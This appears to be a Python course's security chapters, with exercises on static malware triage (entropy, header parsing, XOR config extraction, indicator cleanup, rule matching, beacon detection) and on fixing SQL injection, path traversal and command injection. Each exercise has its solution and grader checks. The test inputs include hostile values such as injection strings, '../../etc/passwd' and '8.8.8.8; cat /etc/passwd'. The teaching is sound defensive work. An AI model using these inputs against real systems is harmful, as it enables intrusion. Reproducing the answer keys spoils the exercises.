This is the `strings` command, usually the first thing an analyst runs. Addresses, file names and error messages often sit there in plain view. If hardly any text turns up, the sample is probably packed, which is the next level.

## check

- case main: The first sample
- case edges: Short runs, and text at both ends

@@@ level py-47
title: Packed or plain?
act: 6
concepts: entropy, math.log2, Counter
read: malware-static, python-encoding

## brief

Compressed or encrypted data looks random. **Entropy** measures that, from 0 (one byte repeated) to 8 bits per byte (every value equally likely).

For each byte value, let `p` be its share of the data. Entropy is the sum of `-p * log2(p)`.

Each line of `sections.txt` is `<name> <hex>`. Print the entropy to 2 decimal places, with `PACKED` when it is above 7:

```text
.text   3.81
.data   7.16 PACKED
```

Pad the name to 8 characters. An empty section, written as `-`, scores 0.

## files

```file sections.txt
.text 480090fc5d00ec10e80010108b008b89108b740000485d00898900e8100fec5d008b4889898be8008b4548ec000f550ffc835d0f480f1000740083e8ece8485dc3fc5583c3ec0048455548554500ec484848455d10835de8c3005d740089898989450f45555d008b748945fce883554583ec4510e80ffc00
.rdata 5265706f72742073617665642e20507265737320616e79206b657920746f20636c6f736520746869732077696e646f772e
.data 4e7bd6a17405b4b6bdf3a685224c9de8dad5a9a93c7f4f833aab764bfd5d25345d86b31e033eac98738689621bccdd9188a2658dea1bb70bee4c32c8ccb3d5192d932d33dafbbd2e813aacbb0e42eb9d39b083843ffa00a298821705039b9bde1357bea9b544454e78870efff3f05e677937d48f4b3c8e8a7a1dd644c06f6a173ea4fa95c8031a99450b68b44b89930740254704476d4ef84c311a684e3920a468bb40a0d4fe7e55a763709b6e9ca050efbcde115a443c6218ac9a4668f3d3ee3bcaa4e6413db3583aad35090485289f94a24502e8246c15ad44b5aa81633d3eec5f1a9e33496da35ddd5ccbf83d906055621edf13429f493b33d6fddcf3409e9651be89
.rsrc 0000000000000000000000000000000000000000000000000000000000000000000000000000000069636f6e69636f6e69636f6e69636f6e69636f6e69636f6e
```

```file sections.txt case=odd
.zero 0000000000000000000000000000000000000000000000000000000000000000
.none -
.two 00ff00ff00ff00ff00ff00ff00ff00ff00ff00ff00ff00ff00ff00ff00ff00ff
.all 000102030405060708090a0b0c0d0e0f101112131415161718191a1b1c1d1e1f202122232425262728292a2b2c2d2e2f303132333435363738393a3b3c3d3e3f404142434445464748494a4b4c4d4e4f505152535455565758595a5b5c5d5e5f606162636465666768696a6b6c6d6e6f707172737475767778797a7b7c7d7e7f808182838485868788898a8b8c8d8e8f909192939495969798999a9b9c9d9e9fa0a1a2a3a4a5a6a7a8a9aaabacadaeafb0b1b2b3b4b5b6b7b8b9babbbcbdbebfc0c1c2c3c4c5c6c7c8c9cacbcccdcecfd0d1d2d3d4d5d6d7d8d9dadbdcdddedfe0e1e2e3e4e5e6e7e8e9eaebecedeeeff0f1f2f3f4f5f6f7f8f9fafbfcfdfeff
```

## starter

```python starter
from collections import Counter
from math import log2


def entropy(data):
    return 0


with open("sections.txt") as f:
    for line in f:
        name, text = line.split()
        print(name)
```

## solution

```python solution
from collections import Counter
from math import log2


def entropy(data):
    total = len(data)
    return sum(-n / total * log2(n / total) for n in Counter(data).values())


with open("sections.txt") as f:
    for line in f:
        name, text = line.split()
        data = b"" if text == "-" else bytes.fromhex(text)
        score = entropy(data) + 0.0
        print(f"{name:<8}{score:.2f}" + (" PACKED" if score > 7 else ""))
```

## hints

- `Counter(data)` counts each byte value.
- The share of one value is `n / len(data)`.
- With no data the sum has no terms, so there is nothing to divide by.
- `f"{name:<8}{score:.2f}"` pads the name and rounds the number.

## debrief

Plain code and text score about 3 to 6. Packed code scores above 7. High entropy is a clue, not proof: a PNG or a ZIP file scores high as well.

## check

- case main: A normal sample and a packed section
- case odd: One repeated byte, and nothing at all

@@@ level py-48
title: Read the header
act: 6
concepts: struct, binary formats, little-endian
read: python-struct, malware-static

## brief

Binary formats start with a fixed header. This made-up one, `BPX`, is little-endian:

| Bytes | Field |
| --- | --- |
| 4 | magic, always `BPX1` |
| 1 | version |
| 1 | flags: bit 0 = debug, bit 1 = signed |
| 2 | number of sections |

Then, for each section: an 8-byte name padded with zero bytes, a 4-byte offset and a 4-byte size.

```text
version 3, signed
.code   offset 40 size 24
.cfg    offset 64 size 900 OUT OF FILE
```

- Flags print as `debug`, `signed`, `debug signed` or `no flags`.
- A section that ends beyond the end of the file is marked.
- If the magic is wrong, print `not a BPX file` and nothing else.

## files

```file sample.hex
42505831030202002e636f646500000028000000180000002e63666700000000
4000000084030000005d00ecc3e80f0fc348e8fc0fe889fc550055550089c374
706f72743d383038303b736c6565703d333030
```

```file sample.hex case=flags
42505831010303006c6f6e676573740038000000020000002e78000000000000
3a000000000000002e656e64000000003a0000000a00000061626c6173742062
79746573
```

```file sample.hex case=other
504b030420746869732069732061207a69702c206e6f7420612073616d706c65
2c20686f6e657374
```

## starter

```python starter
import struct

with open("sample.hex") as f:
    data = bytes.fromhex(f.read())

magic, version, flags, count = struct.unpack("<4sBBH", data[:8])
print(magic, version, flags, count)
```

## solution

```python solution
import struct

with open("sample.hex") as f:
    data = bytes.fromhex(f.read())

magic, version, flags, count = struct.unpack("<4sBBH", data[:8])
if magic != b"BPX1":
    print("not a BPX file")
else:
    names = [name for bit, name in ((1, "debug"), (2, "signed")) if flags & bit]
    print(f"version {version},", " ".join(names) or "no flags")
    for index in range(count):
        name, offset, size = struct.unpack_from("<8sII", data, 8 + index * 16)
        label = name.rstrip(b"\0").decode()
        note = " OUT OF FILE" if offset + size > len(data) else ""
        print(f"{label:<8}offset {offset} size {size}{note}")
```

## hints

- In a format string, `<` is little-endian, `4s` four bytes, `B` one byte, `H` two and `I` four.
- `flags & 2` is not zero when bit 1 is set.
- Each section entry is 16 bytes long, and the first starts at byte 8.
- `struct.unpack_from(format, data, position)` reads from the middle of the data.
- `name.rstrip(b"\0")` removes the padding.

## debrief

Windows programs (PE) and Linux programs (ELF) are read in just this way. Malware often carries false sizes to crash analysis tools, so check every number in a header before you use it.

## check

- case main: A section that claims too much
- case flags: Different flags and sections
- case other: Some other kind of file

@@@ level py-87
title: The key is the last byte
act: 6
concepts: XOR, bytes, rolling keys
read: python-encoding, malware-static

## brief

A single XOR key is easy to break, so this sample uses a **rolling** key. The first byte is XORed with a starting key. After that, each byte is XORed with the **encoded** byte before it.

Write two functions that work on `bytes`:

- `decode(data, key)` returns the decoded bytes
- `find_key(data, start)` returns the key (0 to 255) that makes the decoded bytes begin with `start`, or `None`

## starter

```python starter
def decode(data, key):
    return data


def find_key(data, start):
    return None
```

## solution

```python solution
def decode(data, key):
    out = []
    for byte in data:
        out.append(byte ^ key)
        key = byte
    return bytes(out)


def find_key(data, start):
    for key in range(256):
        if decode(data, key).startswith(start):
            return key
    return None
```

```python tail
def encode(text, key):
    out = []
    for byte in text:
        key = byte ^ key
        out.append(key)
    return bytes(out)


sample = encode(b"MZ inert training sample", 0x5A)
print(sample[:6].hex())
print(decode(sample, 0x5A))
print(find_key(sample, b"MZ"), find_key(sample, b"PK"))
print(decode(sample, 0)[1:9])
```

## hints

- Go through the bytes one at a time. In Python, each one is already a number, and `^` is XOR.
- After decoding a byte, the key for the next one is the byte you just **read**, not the one you worked out.
- There are only 256 keys to try.

## debrief

Look at the last line. Even with the wrong key, only the **first** byte is wrong, because every later key is in the data itself. It looks stronger than a single key, and is actually weaker.

## check

- case main: Encoded with 0x5A

@@@ level py-49
title: Peel the layers
act: 6
concepts: base64, repeating-key XOR, zlib, json
read: python-struct, python-encoding, malware-static

## brief

The sample hides its settings under three layers. To read `config.b64`, undo them in order:

1. Base64 decode.
2. The first **4 bytes** are the key. XOR the rest with it, repeating the key as often as needed.
3. Decompress with `zlib`.

You now have JSON. Print the settings sorted by name, and **defang** any text value: `http` becomes `hxxp` and `.` becomes `[.]`.

```text
interval: 300
server: hxxp://updates[.]example/feed
```

If the data does not decompress, print `corrupt config`.

## files

```file config.b64
EzelWmvtsJFSPSV6A7JE8dub5ndOQj5zNKTpXKY/B+G07Fon/LLno7U7FtquYTvPqe/E/zHeZMkwniiS0heF/skfYxye4Yj2fvBFCewha3vq+bMGnLzewaem/9SwpnOY5DTsizNH
```

```file config.b64 case=second
AIF+Qnhb1RQqz1NoS6ws8FLRtGopqFb00lYxDMlSNe9ITVOKSTTMcjGwqO1QUy8SKstTa8rNU0QqtXuwUtPtCNMAkvbEHZyWWoFZfhbY
```

```file config.b64 case=corrupt
EzelWj7esJFSPSV6A7JE8dub5ndOQj5zNKTpXKY/B+G07Fon/LLno7U7FtquYTvPqe/E/zHeZMkwniiS0heF/skfYxye4Yj2fvBFCewha3vq+bMGnLzewaem/9SwpnOY5DTsizNH
```

## starter

```python starter
import base64
import json
import zlib

with open("config.b64") as f:
    raw = base64.b64decode(f.read())

key, body = raw[:4], raw[4:]
print(len(body), "bytes to decode")
```

## solution

```python solution
import base64
import json
import zlib

with open("config.b64") as f:
    raw = base64.b64decode(f.read())

key, body = raw[:4], raw[4:]
packed = bytes(byte ^ key[i % 4] for i, byte in enumerate(body))

try:
    config = json.loads(zlib.decompress(packed))
except zlib.error:
    print("corrupt config")
else:
    for name, value in sorted(config.items()):
        if isinstance(value, str):
            value = value.replace("http", "hxxp").replace(".", "[.]")
        print(f"{name}: {value}")
```

## hints

- `enumerate(body)` gives a position and a byte. The matching key byte is `key[i % 4]`.
- Turn the results back into bytes with `bytes(...)`.
- `zlib.decompress()` raises `zlib.error` when the data is not valid.
- Numbers have no `.replace()`, so check `isinstance(value, str)` first.

## debrief

Pulling out the configuration is often the most useful part of malware analysis: it gives the server addresses to block. Because the key travels with the data, this protects nothing. It only hides the text from a quick look.

## check

- case main: The first sample
- case second: Another key, other settings
- case corrupt: Damaged data

@@@ level py-50
title: Read, never run
act: 6
concepts: tokenising, re.finditer, static analysis
read: malware-safety, python-regex

## brief

Scripts hide words by building them from pieces. `dropper.txt` is a harmless imitation in an invented language. Work out what its variables hold **without running anything**.

Lines you care about look like `let <name> = <piece> + <piece> ...`. A piece is one of:

- `"text"`: plain text
- `chr(104)`: the character with that number
- `rev("txt")`: the text backwards
- the name of a variable set earlier

Print `<name> = <value>` for each `let` line, in order. Ignore every other line.

## files

```file dropper.txt
# invented script, for analysis practice only
let a = "up" + "dat" + chr(101)
let b = chr(46) + rev("elpmaxe")
let host = a + b
wait 5
let path = "/" + rev("txt.eton")
let full = "http" + chr(58) + "//" + host + path
fetch full
```

```file dropper.txt case=tricky
let q = "a + b"
let empty = ""
let w = rev("+") + q + empty
say "let x = no"
let z = chr(72) + chr(105) + rev("") + w
```

## starter

```python starter
import re

values = {}
with open("dropper.txt") as f:
    for line in f:
        print(line.strip())
```

## solution

```python solution
import re

PIECE = re.compile(r'chr\((\d+)\)|rev\("([^"]*)"\)|"([^"]*)"|(\w+)')

values = {}
with open("dropper.txt") as f:
    for line in f:
        match = re.match(r"let (\w+) = (.*)", line)
        if not match:
            continue
        name, expression = match.groups()
        result = ""
        for number, backwards, text, variable in PIECE.findall(expression):
            if number:
                result += chr(int(number))
            elif variable:
                result += values[variable]
            else:
                result += text + backwards[::-1]
        values[name] = result
        print(f"{name} = {result}")
```

## hints

- Splitting on `+` breaks when a plus sign is inside quotes. Search for pieces with a pattern instead.
- One pattern can have a branch for each kind of piece, joined with `|`.
- Put the plain variable name last, or it will match the `chr` in `chr(104)`.
- `findall()` gives one tuple per piece. Only the group that matched is filled in.
- Keep finished values in a dict so later lines can use them.

## debrief

`eval()` would have been quicker, and it would also have run the attacker's code on your machine. Real droppers use the same tricks: joined strings, character codes and reversed text. Read them as data.

## check

- case main: The imitation dropper
- case tricky: Plus signs in quotes, and empty text
- forbid /\b(eval|exec)\s*\(/: Never run a sample. Work it out as text.

@@@ level py-51
title: One list, many styles
act: 6
concepts: normalising, ipaddress, dedupe
read: python-regex, python-ipaddress, malware-iocs

## brief

Three teams defanged their indicators in three different ways. Merge `reports.txt` into one clean list.

1. Undo the defanging: `hxxp` becomes `http`, and `[.]`, `(.)` and `[dot]` become `.`
2. Collect IPv4 addresses, names ending in `.example`, and 64-digit SHA-256 hashes. Lower-case names and hashes.
3. Drop invalid addresses, and any inside `10.0.0.0/8`, `172.16.0.0/12` or `192.168.0.0/16`.
4. Print each indicator once, sorted, grouped as `ip`, `domain`, `sha256`. Defang addresses and names with `[.]`.

```text
ip 203.0.113[.]9
```

Only the **last** dot is replaced in an address. In a name, replace every dot.

## files

```file reports.txt
Team A: beacon to hxxp://CDN[.]example/a and 203.0.113[.]9
Team B: 203[.]0[.]113[.]9 and 198.51.100(.)20, gateway 10.0.4.1
Team B: dropped file 562470CCF5F1076038861E1E00291FBE227191037DF55C9CD430AD22E30945FE
Team C: cdn[dot]example, mail[dot]update[dot]example
Team C: same file 562470ccf5f1076038861e1e00291fbe227191037df55c9cd430ad22e30945fe
```

```file reports.txt case=junk
version 999.1.2.3 of tool, 192.168.1.5 is the lab
hxxps://a.b[.]example:8443/x 172.16.0.9 172.32.0.9
not a hash: abc123
```

## starter

```python starter
import ipaddress
import re

with open("reports.txt") as f:
    text = f.read()

text = text.replace("hxxp", "http")
```

## solution

```python solution
import ipaddress
import re

INTERNAL = [ipaddress.ip_network(n) for n in ("10.0.0.0/8", "172.16.0.0/12", "192.168.0.0/16")]

with open("reports.txt") as f:
    text = f.read().replace("hxxp", "http")
text = re.sub(r"\[\.\]|\(\.\)|\[dot\]", ".", text)

ips = set()
for candidate in re.findall(r"\b\d{1,3}(?:\.\d{1,3}){3}\b", text):
    try:
        address = ipaddress.ip_address(candidate)
    except ValueError:
        continue
    if not any(address in network for network in INTERNAL):
        ips.add(address)

domains = {d.lower() for d in re.findall(r"\b(?:[\w-]+\.)+example\b", text, re.I)}
hashes = {h.lower() for h in re.findall(r"\b[0-9a-f]{64}\b", text, re.I)}

for address in sorted(ips):
    print("ip", "[.]".join(str(address).rsplit(".", 1)))
for domain in sorted(domains):
    print("domain", domain.replace(".", "[.]"))
for digest in sorted(hashes):
    print("sha256", digest)
```

## hints

- Refang the whole text first. One pattern then finds each kind of indicator.
- `re.sub(r"\[\.\]|\(\.\)|\[dot\]", ".", text)` handles all three styles.
- `ipaddress.ip_address()` raises `ValueError` for `999.1.2.3`, and sorts addresses by number.
- `re.I` ignores case. Lower-case the results before they go into a set.
- `text.rsplit(".", 1)` splits at the last dot only.

## debrief

Defanging stops a report from containing live links. Tools need the real form and people need the safe one, so convert on the way in and again on the way out. The rest is removing duplicates.

## check

- case main: Three teams, three styles
- case junk: Version numbers, internal ranges and ports

@@@ level py-52
title: Write the scanner
act: 6
concepts: classes, byte patterns, wildcards
read: malware-rules, python-classes

## brief

Analysts share detections as **rules**: named patterns plus a condition. Build a small version of that idea.

`Rule(name, strings, needs)`:

- `strings` maps a label to a pattern. A normal pattern is text to look for. One in curly brackets is hex, such as `"{4d 5a ?? 00}"`, where `??` stands for any byte.
- `needs` is `"any"`, `"all"` or a number: how many of the patterns must appear.
- `match(data)` returns the sorted labels that were found if the condition is met, otherwise an empty list.

## starter

```python starter
import re


class Rule:
    def __init__(self, name, strings, needs="any"):
        self.name = name

    def match(self, data):
        return []
```

## solution

```python solution
import re


def compile_pattern(text):
    if not text.startswith("{"):
        return re.compile(re.escape(text.encode()))
    parts = text.strip("{}").split()
    return re.compile(b"".join(b"." if p == "??" else re.escape(bytes.fromhex(p)) for p in parts), re.S)


class Rule:
    def __init__(self, name, strings, needs="any"):
        self.name = name
        self.patterns = {label: compile_pattern(text) for label, text in strings.items()}
        self.needed = {"any": 1, "all": len(strings)}.get(needs, needs)

    def match(self, data):
        found = sorted(label for label, pattern in self.patterns.items() if pattern.search(data))
        return found if len(found) >= self.needed else []
```

```python tail
_rules = [
    Rule("lab_header", {"magic": "{42 50 ?? 31}"}),
    Rule("lab_loader", {"name": "loader v2", "url": "cdn.example", "tail": "{00 0a ff}"}, 2),
    Rule("lab_full", {"name": "loader v2", "note": "note.txt"}, "all"),
    Rule("dots", {"dot": "a.c"}),
]
_samples = {
    "one.bin": b"BPX1\x00loader v2\x00\x0a\xff",
    "two.bin": b"\x00BP\n1 http://cdn.example/a note.txt",
    "three.bin": b"abc plain text loader v2 note.txt",
}
for _file, _data in _samples.items():
    for _rule in _rules:
        _hit = _rule.match(_data)
        if _hit:
            print(_file, _rule.name, ",".join(_hit))
    print(_file, "done")
```

## hints

- Turn each pattern into a compiled bytes regex in `__init__`, then `match` only has to search.
- `re.escape()` makes text match exactly, so the dot in `a.c` is only a dot.
- For hex, join `re.escape(bytes.fromhex(part))` for each pair, and use `b"."` for `??`.
- By default `.` does not match a newline byte. The `re.S` flag changes that.
- Turn `"any"` and `"all"` into numbers: 1 and the number of patterns.

## debrief

You have built the core of **YARA**, the tool most teams use for this. Good rules look for several features together. A rule with one common string will flag half of the office.

## check

- case main: Four rules against three samples

@@@ level py-53
title: Calling home
act: 6
concepts: intervals, statistics, grouping
read: malware-iocs, python-csv

## brief

People browse in bursts. Implants call home on a timer. `traffic.csv` has the columns `time` (seconds), `source` and `dest`, in no particular order.

For each source and destination pair with **5 or more** connections, sort the times and take the gaps between them. A pair is a **beacon** when every gap is within 10% of the average gap.

```text
ws-07 -> 203.0.113.50 every 60s (6 calls)
```

Round the average to a whole number. Sort by source, then destination. Print `no beacons` if there are none.

## files

```file traffic.csv
time,source,dest
0,ws-07,203.0.113.50
12,ws-02,198.51.100.7
61,ws-07,203.0.113.50
14,ws-02,198.51.100.7
120,ws-07,203.0.113.50
300,ws-02,198.51.100.7
183,ws-07,203.0.113.50
301,ws-02,198.51.100.7
900,ws-02,198.51.100.7
241,ws-07,203.0.113.50
302,ws-07,203.0.113.50
5,ws-03,192.0.2.10
605,ws-03,192.0.2.10
1205,ws-03,192.0.2.10
```

```file traffic.csv case=none
time,source,dest
0,a,192.0.2.1
50,a,192.0.2.1
100,a,192.0.2.1
150,a,192.0.2.1
215,a,192.0.2.1
```

```file traffic.csv case=two
time,source,dest
4000,b,192.0.2.9
3000,b,192.0.2.9
2000,b,192.0.2.9
1000,b,192.0.2.9
0,b,192.0.2.9
10,a,192.0.2.9
20,a,192.0.2.9
30,a,192.0.2.9
41,a,192.0.2.9
51,a,192.0.2.9
```

## starter

```python starter
import csv
from collections import defaultdict

calls = defaultdict(list)
with open("traffic.csv") as f:
    for row in csv.DictReader(f):
        calls[row["source"], row["dest"]].append(row["time"])

for pair, times in calls.items():
    print(pair, times)
```

## solution

```python solution
import csv
from collections import defaultdict

calls = defaultdict(list)
with open("traffic.csv") as f:
    for row in csv.DictReader(f):
        calls[row["source"], row["dest"]].append(int(row["time"]))

beacons = 0
for (source, dest), times in sorted(calls.items()):
    if len(times) < 5:
        continue
    times.sort()
    gaps = [later - earlier for earlier, later in zip(times, times[1:])]
    average = sum(gaps) / len(gaps)
    if all(abs(gap - average) <= average * 0.1 for gap in gaps):
        beacons += 1
        print(f"{source} -> {dest} every {average:.0f}s ({len(times)} calls)")
if not beacons:
    print("no beacons")
```

## hints

- CSV values are text. Convert `time` with `int()` before sorting, or `"900"` comes after `"1205"`.
- `zip(times, times[1:])` pairs each time with the next.
- `all(... for gap in gaps)` is true only if every gap passes.
- `sorted(calls.items())` sorts by the key, which is the source and destination pair.

## debrief

Attackers add random delay, called jitter, to blur this pattern. Defenders answer with looser limits and longer windows. Some honest software also calls home on a timer, so check what the destination is before raising the alarm.

## check

- case main: One beacon among normal traffic
- case none: Almost regular
- case two: Two beacons, out of order

@@@ level py-54
title: Specimen
act: 6
difficulty: boss
concepts: everything from the lab
read: malware-static, malware-iocs, python-struct

## brief

A new sample has arrived, and the team wants a one-page report. `specimen.hex` is a harmless `BPX` file: the 8-byte header (`<4sBBH`: magic, version, flags, section count), then one 16-byte entry per section (`<8sII`: name, offset, size).

Print:

1. `sha256: ` and the first 16 hex digits of the whole file's hash
2. one line per section: name, size and entropy to 2 decimal places, as `.text 96 bytes, entropy 4.31`
3. the settings from the `.cfg` section: a 1-byte key, then JSON with every byte XORed with that key. Print them sorted by name, as `server = ...`, with every `.` in a text value written as `[.]`.
4. `score: <n>` and a verdict, scoring:
   - 40 if there is a `.cfg` section
   - 30 if any section's entropy is above 7
   - 20 if the text `disable-alerts` appears anywhere in the file
   - 10 if the signed flag (bit 1) is **not** set

The verdict is `malicious` from 70, `suspicious` from 30, otherwise `clean`.

## files

```file specimen.hex
42505831040104002e7465787400000048000000600000002e64617461000000
a8000000000100002e73747200000000a8010000180000002e63666700000000
c0010000470000004500c38b55c383ec0f8b905d5dfc90ec74004574835d8bc3
7448ecfcec0fe8ec005d108b744500108310740f905d89004855e85d00000f00
8be800485583909000ec0f4510e84510558974480f00104889ec9074555de848
5de810551089749014ce5f14e754c3d6005d113b1fa4a0175a9c669babf1928d
3594c0af9942dd5cde9d7bfeaded26b524f3b25543b72075d76a24483d193aa2
043d0156376bc2e25ddc6d19f67df9b3ad0c6cb9bc026d06de35ac42a1bbe08d
be3e834ccb8ad7721c3358e4cdae43db55cc08fd12f020493f985c9984c09f24
407c45b3f52af8def92701772cee3b7612bad7980018f702f414ea2b450565f8
cef949f43a2b7e17816add55d501c621cd1c965e5a2ec73581376e74db6dcfbe
55949a051077804552f3ece2a54a815afc95eb3f9529903454732d73ac1351d1
ca49fba34c69fd927c245208006ca758ca58160437ec1477843e60026257eef4
40406bd95279f4bb64697361626c652d616c65727473006e6f74652e74787400
6b1049180e191d0e1949514b49190e070a12450e130a061b070e49474b491b04
191f49514b535f5f58474b490d0a0707090a080049514b495a5253455e5a455a
5b5b455d5a4916
```

```file specimen.hex case=tool
42505831090202002e7465787400000028000000500000002e73747200000000
7800000020000000fc898b55908900c3550083487400c3830089104848834545
0f00ecfc0f458383c300e855fcfc8b8910558bec0010fce8905545834500838b
00008989558b10fc00900045898300c30000c35d100f83e84261636b75702066
696e697368656420776974686f7574206572726f72732e00
```

```file specimen.hex case=middling
42505831020202002e7465787400000028000000400000002e63666700000000
6800000030000000005574fc000000ec5dfc008900905d5583900f74830fc30f
8b8b89fc555dfc555dec0000005d00c3005589559055ec00000f89748b834889
7448c300ece848482f540d5c4a5d594a5d0d150f0d46415b5d4e414a5b014a57
4e425f434a0d030f0d594a5d4d405c4a0d150f5b5d5a4a52
```

## starter

```python starter
import hashlib
import json
import struct
from collections import Counter
from math import log2

with open("specimen.hex") as f:
    data = bytes.fromhex(f.read())


def entropy(block):
    return 0


def read_sections(data):
    """Return a dict of section name to its bytes."""
    return {}


# 1. hash  2. sections  3. settings  4. score and verdict
```

## solution

```python solution
import hashlib
import json
import struct
from collections import Counter
from math import log2

with open("specimen.hex") as f:
    data = bytes.fromhex(f.read())


def entropy(block):
    total = len(block)
    return sum(-n / total * log2(n / total) for n in Counter(block).values())


def read_sections(data):
    """Return a dict of section name to its bytes."""
    count = struct.unpack_from("<H", data, 6)[0]
    sections = {}
    for index in range(count):
        name, offset, size = struct.unpack_from("<8sII", data, 8 + index * 16)
        sections[name.rstrip(b"\0").decode()] = data[offset:offset + size]
    return sections


print("sha256:", hashlib.sha256(data).hexdigest()[:16])
sections = read_sections(data)
for name, block in sections.items():
    print(f"{name} {len(block)} bytes, entropy {entropy(block):.2f}")

score = 0
if ".cfg" in sections:
    score += 40
    key, body = sections[".cfg"][0], sections[".cfg"][1:]
    settings = json.loads(bytes(byte ^ key for byte in body))
    for name, value in sorted(settings.items()):
        if isinstance(value, str):
            value = value.replace(".", "[.]")
        print(f"{name} = {value}")
if any(entropy(block) > 7 for block in sections.values()):
    score += 30
if b"disable-alerts" in data:
    score += 20
if not data[5] & 2:
    score += 10

verdict = "malicious" if score >= 70 else "suspicious" if score >= 30 else "clean"
print(f"score: {score}")
print(f"verdict: {verdict}")
```

## hints

- You have written most of this already: the header in **Read the header**, entropy in **Packed or plain?** and XOR in **Peel the layers**.
- A dict of section name to bytes makes every later step short.
- `data[5]` is the flags byte. Indexing bytes gives a number.
- The first byte of `.cfg` is the key and the rest is the message.
- Build the score a step at a time, and print it while you debug.

## debrief

Hash, structure, strings, settings, verdict: that is the shape of a real triage report, and you did it all without running the sample. A score like this only sorts the queue. A person still makes the decision.

## check

- case main: The new sample
- case tool: A signed in-house tool
- case middling: Not so clear

@@@ level py-17
title: Query injection
act: 7
concepts: sqlite3, parameterised queries, SQL injection
read: python-sqlite, vuln-sql-injection

## brief

A colleague's lookup function builds SQL by pasting the name into the query with an f-string. Run it and look at the output: the name `' OR '1'='1` returns **every user**, and the `UNION` input reads the whole table.

Fix `find_user` so the name is passed as a **parameter** (a `?` placeholder plus a tuple of values), never pasted into the SQL text. Normal lookups must keep working; the attack strings must return an empty list.

## starter

```python starter
import sqlite3

def find_user(conn, name):
    query = f"SELECT name, role FROM users WHERE name = '{name}'"
    return conn.execute(query).fetchall()
```

## solution

```python solution
import sqlite3

def find_user(conn, name):
    query = "SELECT name, role FROM users WHERE name = ?"
    return conn.execute(query, (name,)).fetchall()
```

```python tail
conn = sqlite3.connect(":memory:")
conn.execute("CREATE TABLE users (name TEXT, role TEXT)")
conn.executemany("INSERT INTO users VALUES (?, ?)", [("alice", "admin"), ("bob", "analyst"), ("carol", "analyst")])
for name in ["alice", "bob", "nobody", "' OR '1'='1", "alice'--", "x' UNION SELECT name, role FROM users--"]:
    print(repr(name), "->", find_user(conn, name))
```

## hints

- Put a `?` where the value goes: `"... WHERE name = ?"`.
- Pass the values as the second argument to `execute`: `conn.execute(query, (name,))`. The comma makes it a one-item tuple.
- With a placeholder, the database treats the input as data only, so quotes in the name cannot end the string.

## debrief

SQL injection (CWE-89) has been on the OWASP Top 10 since the list began. Escaping quotes by hand is not the fix: placeholders are, because the query and the data travel separately. Every database library has them (`?` in sqlite3, `%s` in psycopg, bound parameters in SQLAlchemy), and ORMs use them for you.

## check

- case main: Normal lookups and attack strings
- require /\?/: Use a ? placeholder in the query.
- forbid /\{name\}|%\s*name|\.format\(|\+\s*name|name\s*\+/: Do not build the query text from the name.

@@@ level py-18
title: Path traversal
act: 7
concepts: posixpath, normalising paths, allow-listing
read: python-paths, vuln-path-traversal

## brief

A download endpoint serves reports from `/srv/reports`. It joins the requested name onto that folder, which means `../../etc/passwd` walks straight out of it.

Write `safe_path(requested)`. It returns the full, normalised path when the result stays **inside** `BASE`, and otherwise raises `ValueError("outside the reports folder")`.

Watch for the sneaky one: `/srv/reports-old` starts with the text `/srv/reports` but is a different folder.

## starter

```python starter
import posixpath

BASE = "/srv/reports"

def safe_path(requested):
    # Return the full path, or raise ValueError("outside the reports folder").
    return posixpath.join(BASE, requested)
```

## solution

```python solution
import posixpath

BASE = "/srv/reports"

def safe_path(requested):
    full = posixpath.normpath(posixpath.join(BASE, requested))
    if full != BASE and not full.startswith(BASE + "/"):
        raise ValueError("outside the reports folder")
    return full
```

```python tail
for req in ["q1/summary.txt", "q1/../q2/summary.txt", "../../etc/passwd", "q1/../../secrets.txt", "/etc/shadow", "../reports-old/payroll.csv", "./q3//draft.txt", ".."]:
    try:
        print(req, "->", safe_path(req))
    except ValueError as error:
        print(req, "-> blocked:", error)
```

## hints

- `posixpath.join(BASE, requested)` then `posixpath.normpath(...)` resolves the `..` parts. Note that joining an absolute path such as `/etc/shadow` throws `BASE` away.
- After normalising, the path is safe only if it equals `BASE` or starts with `BASE + "/"`.
- The trailing slash in the check is what stops `/srv/reports-old`.

## debrief

Path traversal (CWE-22) still turns up in VPNs, file servers and web apps every year. Two habits prevent it: normalise first, then check against the allowed folder with a separator-aware test (`os.path.commonpath` or the trailing-slash check). Better still, map IDs to files on the server so users never send a path at all.

## check

- case main: Normal requests and escapes

@@@ level py-19
title: Shell game
act: 7
concepts: ipaddress, regular expressions, argument lists
read: python-subprocess, vuln-command-injection

## brief

A network tool builds a shell command with `"ping -c 1 " + host`. A host of `8.8.8.8; cat /etc/passwd` runs a second command, and a "host" of `-oProxyCommand=...` is read as an option instead of a name.

Rewrite `ping_command(host)` so it returns an **argument list** for `subprocess.run` (no shell): `["ping", "-c", "1", host]`. Before that, validate the host. Accept it only if it is:

- a valid IP address (use `ipaddress.ip_address`), or
- a hostname: dot-separated labels of letters, digits and hyphens, where no label starts or ends with a hyphen

Otherwise raise `ValueError(f"refusing {host!r}")`.

## starter

```python starter
import ipaddress
import re

def ping_command(host):
    return "ping -c 1 " + host
```

## solution

```python solution
import ipaddress
import re

LABEL = r"[A-Za-z0-9](?:[A-Za-z0-9-]{0,61}[A-Za-z0-9])?"
HOSTNAME = re.compile(rf"^{LABEL}(?:\.{LABEL})*$")

def is_ip(host):
    try:
        ipaddress.ip_address(host)
        return True
    except ValueError:
        return False

def ping_command(host):
    if not (is_ip(host) or HOSTNAME.fullmatch(host)):
        raise ValueError(f"refusing {host!r}")
    return ["ping", "-c", "1", host]
```

```python tail
for host in ["8.8.8.8", "intranet.local", "2001:db8::1", "web-01.corp.example", "8.8.8.8; cat /etc/passwd", "$(reboot)", "-oProxyCommand=evil", "bad-.example", "a b", ""]:
    try:
        print(repr(host), "->", ping_command(host))
    except ValueError as error:
        print(repr(host), "-> error:", error)
```

## hints

- `ipaddress.ip_address(host)` raises `ValueError` for anything that is not an address; wrap it in `try`/`except`.
- One label is `[A-Za-z0-9](?:[A-Za-z0-9-]{0,61}[A-Za-z0-9])?`; a hostname is one label followed by any number of `.label`.
- Use `fullmatch` (or anchor with `^...$`) so the whole string has to match.
- Return a list, not a string: with `subprocess.run(list)` there is no shell to inject into.

## debrief

Command injection (CWE-78) needs a shell; argument injection (CWE-88) needs only an option-shaped value. Passing a list to `subprocess.run` (and never `shell=True` with user input) removes the first; validating the value (or putting `--` before it, for tools that support it) removes the second.

## check

- case main: Good hosts and injection attempts
- forbid /return\s+["']ping|\+\s*host/: Return a list of arguments, not a command string.

@@@ level py-20
title: Dependency audit
act: 7
concepts: parsing requirements, version tuples, advisories
read: python-parsing, vuln-dependencies

## brief

